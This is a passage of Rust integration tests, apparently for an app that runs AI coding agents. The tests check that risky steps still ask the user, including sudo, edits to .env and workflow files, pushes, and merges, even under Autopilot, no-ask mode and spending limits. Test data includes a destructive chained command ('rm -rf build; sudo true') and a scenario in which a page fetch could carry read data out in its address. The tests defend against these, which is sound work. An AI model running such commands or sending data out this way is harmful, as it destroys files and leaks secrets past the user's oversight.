#[tokio::test(flavor = "multi_thread")]
async fn a_running_task_can_be_told_to_stop_asking() {
    let Some(t) = setup("no-ask") else { return };
    let id = t.start("NO_ASK", "code").await;
    let r = t.until(&id, "path", |r| !r.gates.is_empty()).await;
    assert!(r.gates[0].kind == "path" && r.gates[0].payload["auto"] == true, "{r:#?}");
    // It answers what the task waits for, and what comes after.
    t.engine.set_access(&id, false, true).await.unwrap();
    if !boxed() {
        // Without a sandbox nothing keeps a deletion inside the copy.
        t.gate(&id, "command", json!({ "approved": true })).await;
    }
    // One harmless part does not excuse the other.
    let r = t.until(&id, "sudo", |r| r.gates.iter().any(|g| g.payload["command"] == "rm -rf build; sudo true")).await;
    assert_eq!((&r.gates[0].payload["auto"], &r.gates[0].payload["reason"]), (&json!(false), &json!("Runs with administrator rights")));
    t.engine.answer(&id, &r.gates[0].id, json!({ "approved": false })).unwrap();
    let r = t.done(&id).await;
    assert_eq!(std::fs::read_to_string(Path::new(r.worktree.as_ref().unwrap()).join(".env")).unwrap().replace("\r\n", "\n").replace('\n', ""), "A=1B=2");
    // And the next message keeps to it, until it is turned off again.
    t.engine.send(&id, "NO_ASK").unwrap();
    let r = t.until(&id, "a command", |r| !r.gates.is_empty()).await;
    assert_eq!(r.gates[0].kind, "command", "{r:#?}");
    t.engine.stop(&id);
    t.done(&id).await;
    t.engine.set_access(&id, false, false).await.unwrap();
    t.engine.send(&id, "NO_ASK").unwrap();
    let r = t.until(&id, "path", |r| !r.gates.is_empty()).await;
    assert_eq!(r.gates[0].kind, "path");
    t.engine.stop(&id);
    t.done(&id).await;

    // From Autopilot back to Edit, it asks at once: nothing of Autopilot stays behind.
    let id = t.start_with("NO_ASK_LATE", "code", |r| (r.autopilot, r.no_ask) = (true, true)).await;
    t.until(&id, "the first write", |r| tool(r, "write").iter().any(|m| m.output.is_some())).await;
    t.engine.set_access(&id, false, false).await.unwrap();
    let r = t.until(&id, "a sensitive file", |r| !r.gates.is_empty()).await;
    assert_eq!((r.gates[0].kind.as_str(), &r.gates[0].payload["path"]), ("path", &json!(".env.local")), "{r:#?}");
    t.gate(&id, "path", json!({ "approved": false })).await;
    let r = t.until(&id, "sudo", |r| !r.gates.is_empty()).await;
    assert_eq!(r.gates[0].payload["command"], "sudo true");
    t.gate(&id, "command", json!({ "approved": false })).await;
    t.done(&id).await;

    // Autopilot halfway approves the plan it waits for too.
    let id = t.start_with("PLAN it", "code", |r| r.plan_first = true).await;
    t.until(&id, "plan", |r| !r.gates.is_empty()).await;
    t.engine.set_access(&id, true, true).await.unwrap();
    let r = t.done(&id).await;
    assert!(Path::new(r.worktree.as_ref().unwrap()).join("late.txt").exists(), "{r:#?}");

    // A review that only reads has nothing to choose. A question can start work from the user's day, but not edit.
    let id = t.start("LOOP_ASK", "review").await;
    assert!(t.engine.set_access(&id, false, true).await.unwrap_err().contains("read-only"));
    t.engine.stop(&id);
    t.done(&id).await;
    let id = t.start("LOOP_ASK", "ask").await;
    assert!(t.engine.set_access(&id, true, true).await.unwrap_err().contains("read-only"));
    t.engine.stop(&id);
    t.done(&id).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn allowing_a_kind_of_command_lasts_for_the_whole_task() {
    let Some(t) = setup("allow-kind") else { return };
    let id = t.start_with("BASH_MORE", "code", |r| r.untrusted = true).await;
    let yes = json!({ "approved": true, "remember": true });
    for turn in 0..2 {
        if turn == 0 {
            t.gate(&id, "command", yes.clone()).await;
        }
        // The other ordinary commands don't ask, and the risky one still does.
        let r = t.until(&id, "sudo", |r| !r.gates.is_empty()).await;
        assert_eq!((&r.gates[0].payload["command"], &r.gates[0].payload["kinds"]), (&json!("sudo true"), &json!(["cmd:sudo true"])), "{r:#?}");
        t.gate(&id, "command", json!({ "approved": false })).await;
        t.done(&id).await;
        if turn == 0 {
            t.engine.send(&id, "BASH_MORE").unwrap();
        }
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn what_was_allowed_follows_the_access_a_task_has_now() {
    let Some(t) = setup("allow-now") else { return };
    let id = t.start("DELETE", "code").await;
    t.gate(&id, "command", json!({ "approved": true, "remember": true })).await;
    t.done(&id).await;
    // Whatever was allowed before, Autopilot runs nothing risky. Back on Edit, it is still allowed.
    for (autopilot, runs) in [(true, false), (false, true), (true, false)] {
        t.engine.set_access(&id, autopilot, false).await.unwrap();
        t.engine.send(&id, "DELETE").unwrap();
        let r = t.done(&id).await;
        let last = *tool(&r, "bash").last().unwrap();
        assert!(last.ok == Some(runs) && last.output.as_deref().unwrap_or("").contains("nobody is watching") != runs, "autopilot {autopilot}: {r:#?}");
    }

    // A page can take what was read along in its address. With outside text, that asks whatever the access is.
    let id = t.start_with("LOOK_OUT", "code", |r| r.untrusted = true).await;
    t.until(&id, "the page", |r| !r.gates.is_empty()).await;
    for (autopilot, no_ask) in [(false, true), (true, false), (true, true)] {
        t.engine.set_access(&id, autopilot, no_ask).await.unwrap();
        assert_eq!(t.engine.get_run(&id).unwrap().gates.len(), 1, "autopilot {autopilot}, no_ask {no_ask}");
    }
    t.gate(&id, "command", json!({ "approved": false })).await;
    t.done(&id).await;
}

#[tokio::test(flavor = "multi_thread")]
async fn risky_actions_need_approval_and_publishing_is_blocked() {
    let Some(t) = setup("risk") else { return };
    let id = t.start("RISK it", "code").await;
    t.gate(&id, "path", json!({ "approved": false, "feedback": "Leave auth alone" })).await;
    t.gate(&id, "command", json!({ "approved": false })).await;
    let mut last = String::new();
    for file in [".env", ".github/workflows", ".env", ".env", ".env", ".env"] {
        let r = t.until(&id, file, |r| r.gates.iter().any(|g| g.id != last && g.payload["reason"] == format!("May change a sensitive file: {file}"))).await;
        last = r.gates[0].id.clone();
        t.engine.answer(&id, &r.gates[0].id, json!({ "approved": false })).unwrap();
    }
    let r = t.done(&id).await;
    let writes = tool(&r, "write");
    assert!(writes[0].output.as_ref().unwrap().contains("Leave auth alone"));
    assert!(writes[1].output.as_ref().unwrap().contains("Only files inside"));
    assert!(tool(&r, "bash")[0].output.as_ref().unwrap().contains("Tota pushes"));
    assert_eq!(r.status, Status::Done);
    assert!(read_audit(&t.engine.paths, 10).iter().any(|a| a.action == "sensitive_path"));
}

#[tokio::test(flavor = "multi_thread")]
async fn ask_mode_cannot_write() {
    let Some(t) = setup("ask") else { return };
    std::fs::write(t.repo.join("base.txt"), "changed\n").unwrap();
    let id = t.start("READONLY", "ask").await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Done, "{r:#?}");
    assert!(!t.repo.join("nope.txt").exists());
    assert!(tool(&r, "git_read")[0].output.as_ref().unwrap().contains("+changed"));
}

/// From a task to a merged pull request with nobody answering anything.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn autopilot_carries_a_task_to_merge() {
    let Some(t) = setup("autopilot") else { return };
    if live_repo().is_some() {
        return;
    }
    sh(&t.repo, "git init -q --bare ../remote.git && git remote add origin \"$PWD/../remote.git\" && git push -q origin main");
    let github = |head: &str, state: &str, conclusion: &str| {
        let v = json!({ "url": "https://github.com/acme/app/pull/7", "number": 7, "state": state, "isDraft": true, "reviewDecision": "", "headRefOid": head,
            "statusCheckRollup": [{ "name": "test", "conclusion": conclusion, "detailsUrl": "https://github.com/acme/app/actions/runs/1/job/2" }] });
        std::fs::write(t.repo.join("../gh.json"), v.to_string()).unwrap();
    };
    let asked = || std::fs::read_to_string(t.repo.join("../gh.log")).unwrap_or_default();
    github("", "OPEN", "");
    let auto = |r: &mut StartRequest| r.autopilot = true;
    let settled = async |id: &str, sha: Option<String>| t.until(id, "pull request", |r| r.pr.is_some() && r.status == Status::Done && r.published_sha.is_some() && r.published_sha != sha).await;

    let id = t.start_with("AUTO it", "code", auto).await;
    let r = settled(&id, None).await;
    assert!(r.messages.iter().all(|m| !m.text.starts_with("You answered") && !m.text.starts_with("Approved")), "{r:#?}");
    assert!(tool(&r, "bash")[0].output.as_ref().unwrap().contains("nobody is watching"));
    assert!(asked().contains("--title Add hello"));

    // Polling, as the app does: right after publishing, the task may not be free yet.
    let poll = async |id: &str, f: &dyn Fn(&Run) -> bool| {
        for _ in 0..100 {
            t.engine.refresh_prs().await;
            let r = t.engine.get_run(id).unwrap();
            if f(&r) {
                return r;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        panic!("autopilot did not act: {:#?}", t.engine.get_run(id));
    };

    // A failure reported for another commit is ignored; one for this commit is fixed and pushed.
    tokio::time::sleep(Duration::from_millis(100)).await;
    let older = sh(&t.repo, "git rev-parse main");
    github(&older, "OPEN", "FAILURE");
    t.engine.refresh_prs().await;
    assert_eq!(t.engine.get_run(&id).unwrap().auto_rounds, 0);
    let mut sha = r.published_sha.unwrap();
    for round in 1..=3 {
        github(&sha, "OPEN", "FAILURE");
        poll(&id, &|r| r.auto_rounds == round).await;
        sha = settled(&id, Some(sha)).await.published_sha.unwrap();
    }
    assert_eq!(sh(&t.repo, &format!("git --git-dir ../remote.git rev-parse {}", t.engine.get_run(&id).unwrap().branch.unwrap())), sha);

    // It merges only where the project allows it, and only the commit it checked.
    github(&sha, "OPEN", "SUCCESS");
    t.engine.refresh_prs().await;
    assert!(!asked().contains("pr merge"));
    let mut c = t.engine.config();
    let ws = t.engine.get_run(&id).unwrap().workspace;
    c.workspaces.insert(ws, WorkspaceConfig { auto_merge: true, ..Default::default() });
    t.engine.save_config(c).unwrap();
    // Not while it can't tell whether a reviewer waits.
    t.engine.refresh_prs().await;
    let r = t.engine.get_run(&id).unwrap();
    assert!(!asked().contains("pr merge") && r.watch.as_ref().is_some_and(|w| w.trouble && w.text.contains("comments could not be read")), "{r:#?}");
    std::fs::create_dir_all(t.repo.join("../gh.d")).unwrap();
    std::fs::write(t.repo.join("../gh.d/api-graphql"), r#"{"data":{"viewer":{"login":"me"},"repository":{}}}"#).unwrap();
    poll(&id, &|r| r.pr.as_ref().unwrap().state == "MERGED").await;
    assert!(asked().contains(&format!("--squash --match-head-commit {sha}")), "{}", asked());

    // It gives up after three attempts.
    let id = t.start_with("AUTO again", "code", auto).await;
    let mut sha = settled(&id, None).await.published_sha.unwrap();
    for round in 1..=3 {
        github(&sha, "OPEN", "FAILURE");
        poll(&id, &|r| r.auto_rounds == round).await;
        sha = settled(&id, Some(sha)).await.published_sha.unwrap();
    }
    // Only a failure of the newest commit counts.
    github(&older, "OPEN", "FAILURE");
    for _ in 0..3 {
        t.engine.refresh_prs().await;
    }
    assert!(t.engine.get_run(&id).unwrap().autopilot);
    github(&sha, "OPEN", "FAILURE");
    let r = poll(&id, &|r| r.auto_held).await;
    assert!(r.messages.last().unwrap().text.contains("after 3 attempts"), "{r:#?}");

    // Turned on again, it starts over on the same commit. At the spending limit it says so instead of waiting in silence.
    let cap = |usd: f64| {
        let mut c = t.engine.config();
        c.daily_cap_usd = usd;
        t.engine.save_config(c).unwrap();
    };
    t.engine.set_access(&id, true, false).await.unwrap();
    cap(0.01);
    let r = poll(&id, &|r| r.auto_held).await;
    assert!(r.messages.last().unwrap().text.contains("spending limit"), "{r:#?}");
    cap(0.0);
    t.engine.set_access(&id, true, false).await.unwrap();
    poll(&id, &|r| r.auto_rounds == 1).await;
    let sha = settled(&id, Some(sha)).await.published_sha.unwrap();

    // Paused, it waits. A failing commit from someone else is theirs to look at.
    github(&sha, "OPEN", "FAILURE");
    t.engine.set_paused(true);
    t.engine.refresh_prs().await;
    assert!(t.engine.get_run(&id).unwrap().autopilot);
    t.engine.set_paused(false);
    github("0123456789012345678901234567890123456789", "OPEN", "FAILURE");
    let r = poll(&id, &|r| r.auto_held).await;
    assert!(r.messages.last().unwrap().text.contains("Someone pushed another commit"), "{r:#?}");

    // Sensitive files never go out without the user.
    let id = t.start_with("AUTO_SENSITIVE", "code", auto).await;
    let r = t.until(&id, "hand back", |r| r.auto_held).await;
    assert_eq!(r.status, Status::Review);
    assert!(r.pr.is_none());

    // A plan that was never approved does not hold it up.
    let id = t.start_with("PLAN it", "code", |r| r.plan_first = true).await;
    t.until(&id, "plan", |r| !r.gates.is_empty()).await;
    t.engine.stop(&id);
    t.done(&id).await;
    t.engine.set_access(&id, true, false).await.unwrap();
    assert!(!t.engine.get_run(&id).unwrap().plan_first);

    // At the step limit it hands back, with the choice to go on.
    let mut c = t.engine.config();
    c.max_steps_per_run = 5;
    t.engine.save_config(c).unwrap();
    let id = t.start_with("LOOP", "code", auto).await;
    let r = t.until(&id, "step limit", |r| r.gates.iter().any(|g| g.kind == "steps") && r.auto_held).await;
    assert_eq!(r.status, Status::Waiting);
    t.engine.stop(&id);
    t.done(&id).await;

    // Let go on, it goes on as before: what the user chose stays, so it does not start asking.
    let id = t.start_with("LOOP_ASK", "code", |r| (r.autopilot, r.no_ask) = (true, true)).await;
    t.gate(&id, "steps", json!({ "approved": true })).await;
    let r = t.done(&id).await;
    assert!(r.autopilot && r.no_ask && !r.auto_held, "{r:#?}");

    // Choosing Autopilot is no answer to the limit, and says so.
    let id = t.start("LOOP_ASK", "code").await;
    t.until(&id, "step limit", |r| !r.gates.is_empty()).await;
    t.engine.set_access(&id, true, true).await.unwrap();
    let r = t.engine.get_run(&id).unwrap();
    assert!(r.auto_held && r.gates.len() == 1, "{r:#?}");
    t.gate(&id, "steps", json!({ "approved": true })).await;
    assert!(!t.done(&id).await.auto_held);

    // One that waits for a review of its changes still does after the limit.
    t.engine.take_up(&id, "LOOP_ASK".into(), false).unwrap();
    t.gate(&id, "steps", json!({ "approved": true })).await;
    t.gate(&id, "question", json!({ "answer": "Yes" })).await;
    let r = t.done(&id).await;
    assert!(r.autopilot && r.auto_held, "{r:#?}");
}

/// Without the OS sandbox (as on Linux and Windows) a task switched to editing
/// must still never touch the user's own folder.
#[tokio::test(flavor = "multi_thread")]
async fn access_switched_without_a_sandbox_stays_in_the_copy() {
    let Some(t) = setup("switch-plain") else { return };
    let mut c = t.engine.config();
    c.sandbox = false;
    t.engine.save_config(c).unwrap();
    let id = t.start("READONLY", "ask").await;
    t.done(&id).await;
    t.engine.allow_edits(&id, false, false, false).await.unwrap();
    t.engine.send(&id, "BUILD now").unwrap();
    let r = t.done(&id).await;
    assert!(!t.repo.join("hello.txt").exists(), "wrote to the user's folder");
    assert_eq!(r.status, Status::Review, "{r:#?}");
    assert!(Path::new(r.worktree.as_ref().unwrap()).join("hello.txt").exists());
    let session = std::fs::read_to_string(r.session_file.unwrap()).unwrap();
    let head: Value = serde_json::from_str(session.lines().next().unwrap()).unwrap();
    assert_eq!(head["cwd"].as_str(), r.worktree.as_deref());
}

/// Every kind of task can be read-only or allowed to edit, and only ever edits its own copy.
#[tokio::test(flavor = "multi_thread")]
async fn access_can_be_chosen() {
    let Some(t) = setup("ask-edit") else { return };
    std::fs::write(t.repo.join("base.txt"), "mine\n").unwrap();

    // From the start.
    let r = t.done(&t.start_with("BUILD it", "ask", |r| r.can_edit = Some(true)).await).await;
    assert_eq!(r.status, Status::Review, "{r:#?}");
    assert!(!t.repo.join("hello.txt").exists());
    assert!(Path::new(r.worktree.as_ref().unwrap()).join("hello.txt").exists());
    // Its files can be read as they were shown.
    let shown = t.engine.changes(&r.id, false).await.unwrap();
    assert!(t.engine.file(&r.id, &shown.tree, "hello.txt").await.unwrap().contains("hello"));
    assert!(t.engine.file(&r.id, &shown.tree, "../base.txt").await.is_err() && t.engine.file(&r.id, "--help", "hello.txt").await.is_err());

    // Partway through: read-only until allowed, then in a copy of its own.
    let id = t.start("READONLY", "ask").await;
    let r = t.done(&id).await;
    assert!(r.worktree.is_none() && !r.edits());
    t.engine.send(&id, "MORE still read-only").unwrap();
    t.done(&id).await;
    assert!(!t.repo.join("more.txt").exists());
    t.engine.allow_edits(&id, false, false, true).await.unwrap();
    t.engine.send(&id, "BUILD now").unwrap();
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Review, "{r:#?}");
    let copy = PathBuf::from(r.worktree.as_ref().unwrap());
    assert!(copy.join("hello.txt").exists() && !t.repo.join("hello.txt").exists());
    assert_eq!(tool(&r, "bash")[0].output.as_ref().unwrap().lines().next(), Some("hello"), "shell runs in the copy");
    assert_eq!(std::fs::read_to_string(copy.join("base.txt")).unwrap().trim(), "mine");

    // A review that may edit, with a plan first when switched on later.
    let id = t.start("READONLY", "review").await;
    t.done(&id).await;
    t.engine.allow_edits(&id, true, false, false).await.unwrap();
    t.engine.send(&id, "PLAN it").unwrap();
    t.gate(&id, "plan", json!({ "approved": true })).await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Review, "{r:#?}");
    assert!(!t.repo.join("late.txt").exists() && !t.repo.join("early.txt").exists());

    // Code can be read-only, and then has no copy, no shell and no way to write.
    let r = t.done(&t.start_with("BUILD it", "code", |r| r.can_edit = Some(false)).await).await;
    assert!(r.worktree.is_none() && !t.repo.join("hello.txt").exists());
    assert!(tool(&r, "write").iter().chain(&tool(&r, "bash")).all(|m| m.ok == Some(false)), "{r:#?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn questions_reach_the_user() {
    let Some(t) = setup("question") else { return };
    let id = t.start("QUESTION", "ask").await;
    t.gate(&id, "question", json!({ "answer": "Tabs" })).await;
    let r = t.done(&id).await;
    assert!(tool(&r, "ask_user")[0].output.as_ref().unwrap().contains("Tabs"));
}

#[tokio::test(flavor = "multi_thread")]
async fn stop_kills_children_quickly() {
    if inside_a_task() {
        return;
    }
    let Some(t) = setup("stop") else { return };
    let id = t.start(&format!("SLEEP 7{}", std::process::id()), "code").await;
    t.until(&id, "sleep", |r| !tool(r, "bash").is_empty()).await;
    let at = std::time::Instant::now();
    t.engine.stop(&id);
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Stopped);
    assert!(at.elapsed() < Duration::from_secs(6));
    gone(&format!("sleep 7{}", std::process::id())).await;
    assert_eq!(tool(&r, "bash")[0].ok, Some(false));

    // Quitting the app kills workers outright, without pi's help.
    let id = t.start(&format!("NAP 8{}", std::process::id()), "code").await;
    t.until(&id, "nap", |r| !tool(r, "bash").is_empty()).await;
    t.engine.kill_all();
    assert_eq!(t.done(&id).await.status, Status::Error);
    gone(&format!("sleep 8{}", std::process::id())).await;
}

fn running(pattern: &str) -> bool {
    if cfg!(windows) {
        let q = format!("@(Get-CimInstance Win32_Process | Where-Object {{ $_.Name -eq 'sleep.exe' -and $_.CommandLine -like '*{}*' }}).Count", pattern.replace("sleep ", ""));
        let o = Command::new("powershell").args(["-NoProfile", "-Command", &q]).output().unwrap();
        return String::from_utf8_lossy(&o.stdout).trim() != "0";
    }
    Command::new("pgrep").args(["-f", pattern]).output().unwrap().status.success()
}

async fn gone(pattern: &str) {
    for _ in 0..40 {
        if !running(pattern) {
            return;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    // Who it belongs to tells how it got away.
    let all = if cfg!(windows) { String::new() } else { String::from_utf8_lossy(&Command::new("ps").args(["-axo", "pid,ppid,pgid,stat,etime,command"]).output().unwrap().stdout).to_string() };
    let left: Vec<&str> = all.lines().filter(|l| l.contains(pattern)).collect();
    panic!("`{pattern}` left behind: {left:#?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn steering_reaches_a_running_task() {
    let Some(t) = setup("steer") else { return };
    let id = t.start("SLOW", "code").await;
    t.until(&id, "bash", |r| !tool(r, "bash").is_empty()).await;
    t.engine.send(&id, "MORE now").unwrap();
    let r = t.done(&id).await;
    assert!(r.messages.iter().any(|m| m.text == "users=2"), "{r:#?}");
    assert_eq!(r.status, Status::Review);
}

#[tokio::test(flavor = "multi_thread")]
async fn model_errors_show_once() {
    let Some(t) = setup("fail") else { return };
    let id = t.start("FAIL", "ask").await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Error);
    let errs: Vec<_> = r.messages.iter().filter(|m| m.role == "error").collect();
    assert_eq!(errs.len(), 1, "{errs:#?}");
    assert!(errs[0].text.contains("bad key"), "{}", errs[0].text);
    // Seeing the failure is remembered and isn't activity. A new failure is news again.
    assert!(!r.seen);
    t.engine.mark_seen(&[id.clone(), "gone".into()]);
    let seen = t.engine.get_run(&id).unwrap();
    assert_eq!((seen.seen, seen.updated_at), (true, r.updated_at));
    t.engine.send(&id, "FAIL").unwrap();
    let again = t.done(&id).await;
    assert_eq!((again.status, again.seen), (Status::Error, false));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_failed_task_goes_on_with_the_same_or_another_model() {
    let Some(t) = setup("again") else { return };
    let id = t.start("FAIL", "ask").await;
    let r = t.done(&id).await;
    assert_eq!((r.status, r.model.as_deref()), (Status::Error, Some("mock/m")));
    t.engine.try_again(&id, Some("mock/eyes")).await.unwrap();
    let r = t.done(&id).await;
    assert_eq!((r.status, r.model.as_deref()), (Status::Done, Some("mock/eyes")), "{r:#?}");
    // It knows what came before, and no words are put in the user's mouth.
    assert!(r.messages.iter().any(|m| m.text == "Went on, users=2") && r.messages.iter().any(|m| m.text == "Trying again with eyes."), "{r:#?}");
    assert_eq!(r.messages.iter().filter(|m| m.role == "user").count(), 1);
    assert!(t.engine.try_again(&id, None).await.is_err(), "only a failed task can be tried again");

    // Right as it fails, before the worker has let go.
    let id = t.start("FAIL", "ask").await;
    t.until(&id, "the failure", |r| r.status == Status::Error).await;
    t.engine.try_again(&id, None).await.unwrap();
    let r = t.done(&id).await;
    assert_eq!((r.status, r.model.as_deref()), (Status::Done, Some("mock/m")));

    // Claude Code can't read pi's session, so it is told everything again.
    let id = t.start("FAIL", "ask").await;
    let pi = t.done(&id).await.session_file.unwrap();
    t.engine.try_again(&id, Some("claude-code/sonnet")).await.unwrap();
    let r = t.done(&id).await;
    assert_eq!(r.model.as_deref(), Some("claude-code/sonnet"));
    assert_ne!(r.session_file.as_ref(), Some(&pi));
}

#[tokio::test(flavor = "multi_thread")]
async fn limits_are_enforced() {
    let Some(t) = setup("limits") else { return };
    let mut c = t.engine.config();
    c.max_steps_per_run = 3;
    t.engine.save_config(c.clone()).unwrap();
    let id = t.start("LOOP", "ask").await;
    t.gate(&id, "steps", json!({ "approved": false })).await;
    let r = t.done(&id).await;
    assert!(r.steps <= 5, "{}", r.steps);

    c.max_steps_per_run = 50;
    c.daily_cap_usd = t.engine.spent_today() + 0.15;
    t.engine.save_config(c).unwrap();
    let id = t.start("LOOP", "ask").await;
    let r = t.done(&id).await;
    assert_eq!(r.status, Status::Error);
    assert!(r.messages.last().unwrap().text.contains("spending limit"), "{r:#?}");
    let e = t.engine.start(StartRequest { prompt: "x".into(), mode: "ask".into(), workspace: t.repo.display().to_string(), ..Default::default() }).await;
    assert!(e.unwrap_err().contains("spending limit"));
}

fn remote(t: &T) {
    sh(&t.repo, "git init -q --bare -b main ../remote.git && git remote add origin \"$PWD/../remote.git\" && git push -q origin main");
}

#[tokio::test(flavor = "multi_thread")]
async fn the_agent_opens_a_pull_request_when_asked() {
    let Some(t) = setup("ask-pr") else { return };
    remote(&t);
    let pushed = |b: &str| sh(&t.repo, &format!("git --git-dir ../remote.git log --format=%s main..{b}"));
    // Even who does not want to be asked sees what leaves the computer.
    let id = t.start_with("ASK_PR", "code", |r| r.no_ask = true).await;
    let g = t.until(&id, "the question", |r| !r.gates.is_empty()).await.gates[0].clone();
    assert_eq!((g.kind.as_str(), &g.payload["title"], &g.payload["base"], &g.payload["files"], &g.payload["commits"]), ("pr", &json!("Add asked"), &json!("main"), &json!(1), &json!([])));
    assert_eq!(sh(&t.repo, "git --git-dir ../remote.git branch --format='%(refname:short)'"), "main", "nothing is pushed before that");
    t.gate(&id, "pr", json!({ "approved": true, "title": "Add what was asked" })).await;
    let r = t.done(&id).await;
    assert_eq!((r.status, r.outcome.as_deref(), r.pr.as_ref().map(|p| p.number)), (Status::Done, Some("pr"), Some(7)), "{r:#?}");
    assert!(tool(&r, "open_pull_request")[0].output.as_ref().unwrap().contains("/pull/7"));
    assert_eq!(pushed(&r.branch.unwrap()), "Add what was asked");

    // Stopped while it is pushed: that shows at once, and it is opened all the same.
    #[cfg(unix)]
    {
        let hook = t.repo.join("../remote.git/hooks/pre-receive");
        std::fs::write(&hook, "#!/bin/sh\ntouch ../begun\nsleep 6\n").unwrap();
        sh(&t.repo, "chmod +x ../remote.git/hooks/pre-receive");
        let id = t.start("ASK_PR", "code").await;
        t.gate(&id, "pr", json!({ "approved": true })).await;
        while !t.repo.join("../begun").exists() {
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
        t.engine.stop(&id);
        t.until(&id, "to stop", |r| r.status == Status::Stopped && r.pr.is_none()).await;
        assert!(t.engine.discard(&id).await.unwrap_err().contains("Wait"), "nothing else touches it meanwhile");
        t.until(&id, "the pull request", |r| r.pr.is_some() && r.status == Status::Done).await;

        // When the agent breaks off meanwhile, the pull request does not hide that.
        std::fs::remove_file(t.repo.join("../begun")).unwrap();
        let id = t.start("ASK_PR", "code").await;
        t.gate(&id, "pr", json!({ "approved": true })).await;
        while !t.repo.join("../begun").exists() {
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
        t.engine.kill_all();
        t.until(&id, "to fail", |r| r.status == Status::Error && r.pr.is_none()).await;
        t.engine.mark_seen(std::slice::from_ref(&id));
        t.until(&id, "the pull request", |r| r.pr.is_some()).await;
        while t.engine.held(&id) {
            tokio::time::sleep(Duration::from_millis(30)).await;
        }
        let r = t.engine.get_run(&id).unwrap();
        assert!(r.status == Status::Error && r.seen, "seen before, so it is no news: {r:#?}");
        std::fs::remove_file(hook).unwrap();
    }

    // Declined, nothing goes out, and the change is still there to look at.
    let id = t.start("ASK_PR", "code").await;
    t.gate(&id, "pr", json!({ "approved": false })).await;
    let r = t.done(&id).await;
    assert!(r.status == Status::Review && r.pr.is_none(), "{r:#?}");
    // Nothing to send, nothing to ask.
    let r = t.done(&t.start("ONLY_PR", "code").await).await;
    assert!(tool(&r, "open_pull_request")[0].output.as_ref().unwrap().contains("no changes"), "{r:#?}");
}

/// Whatever happens to a task, only the user changes what it may do.
#[tokio::test(flavor = "multi_thread")]
async fn a_task_keeps_the_access_the_user_chose() {
    let Some(t) = setup("keep-access") else { return };
    // Without a remote, Autopilot can't open its pull request and has to wait for the user.
    for (autopilot, no_ask) in [(false, false), (false, true), (true, true)] {
        let id = t.start_with("ONLY_PR", "code", |r| (r.autopilot, r.no_ask) = (autopilot, no_ask)).await;
        let same = |when: &str| {
            let r = t.engine.get_run(&id).unwrap();
            assert_eq!((r.autopilot, r.no_ask), (autopilot, no_ask), "{when}: {r:#?}");
        };
        t.done(&id).await;
        same("finished");
        t.engine.send(&id, "MORE please").unwrap();
        t.done(&id).await;
        if autopilot {
            let r = t.until(&id, "to wait for the user", |r| r.auto_held).await;
            assert!(r.messages.last().unwrap().text.starts_with("Autopilot waits for you. "), "{r:#?}");
        }
        same("could not go on");
        t.engine.send(&id, "PLAIN").unwrap();
        assert!(!t.engine.get_run(&id).unwrap().auto_held, "a word from the user and it goes on");
        t.engine.stop(&id);
        t.done(&id).await;
        same("stopped");
        let again = Engine::new(t.engine.paths.home.clone(), Arc::new(|_, _| {}));
        let r = again.get_run(&id).unwrap();
        assert_eq!((r.autopilot, r.no_ask), (autopilot, no_ask), "after a restart");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_branch_that_is_only_here_does_not_stop_a_pull_request() {
    let Some(t) = setup("local-base") else { return };
    remote(&t);
    // On a side branch that was never pushed, or is gone from the remote after its merge.
    sh(&t.repo, "git checkout -q -b side");
    let id = t.start("BUILD it", "code").await;
    t.done(&id).await;
    let to = t.engine.pr_target(&id).await.unwrap().unwrap();
    assert_eq!((to.base.as_str(), to.commits.len()), ("main", 0));
    let req = |id: &str, tree: String, commits| PublishRequest { run_id: id.into(), tree, title: "T".into(), commits, ..Default::default() };
    let tree = t.engine.changes(&id, true).await.unwrap().tree;
    t.engine.publish(req(&id, tree, 0)).await.unwrap();

    // Someone else pushed meanwhile, and the user has commits of their own. Those are named first.
    sh(&t.repo, "git clone -q ../remote.git ../else && cd ../else && git config user.email t@t && git config user.name t && echo z > z && git add z && git commit -qm else && git push -q origin main");
    sh(&t.repo, "echo m > mine.txt && git add mine.txt && git commit -qm 'my own'");
    let refs = sh(&t.repo, "git for-each-ref refs/remotes");
    let id = t.start("BUILD it", "code").await;
    t.done(&id).await;
    assert_eq!(t.engine.pr_target(&id).await.unwrap().unwrap().commits, ["my own"]);
    assert_eq!(sh(&t.repo, "git for-each-ref refs/remotes"), refs, "the user's view of the remote is theirs");
    let tree = t.engine.changes(&id, true).await.unwrap().tree;
    let no = t.engine.publish(req(&id, tree.clone(), 0)).await.unwrap_err();
    assert!(no.contains("1 earlier commit of yours"), "{no}");
    t.engine.publish(req(&id, tree, 1)).await.unwrap();

    // Opening it can fail after the push. The next try opens what was pushed, and what Tota pushed is not listed as the user's.
    let gh = t.repo.join("../gh.d");
    std::fs::create_dir_all(&gh).unwrap();
    std::fs::write(gh.join("pr-create.fail"), "GitHub is down").unwrap();
    let id = t.start("BUILD it", "code").await;
    t.done(&id).await;
    let tree = t.engine.changes(&id, true).await.unwrap().tree;
    #[cfg(unix)]
    {
        assert!(t.engine.publish(req(&id, tree.clone(), 1)).await.unwrap_err().contains("GitHub is down"));
        assert_eq!(t.engine.pr_target(&id).await.unwrap().unwrap().commits, ["my own"]);
    }
    std::fs::remove_file(gh.join("pr-create.fail")).unwrap();
    // The target the user saw is the target it gets.
    let other = PublishRequest { base: "side".into(), ..req(&id, tree.clone(), 1) };
    assert!(t.engine.publish(other).await.unwrap_err().contains("go to `main`"));
    t.engine.publish(req(&id, tree, 1)).await.unwrap();

    // Asked for a pull request of work that is already committed, that is what goes out.
    let id = t.start("ONLY_PR", "code").await;
    let g = t.until(&id, "the question", |r| !r.gates.is_empty()).await.gates[0].clone();
    assert_eq!((&g.payload["files"], &g.payload["commits"]), (&json!(0), &json!(["my own"])));
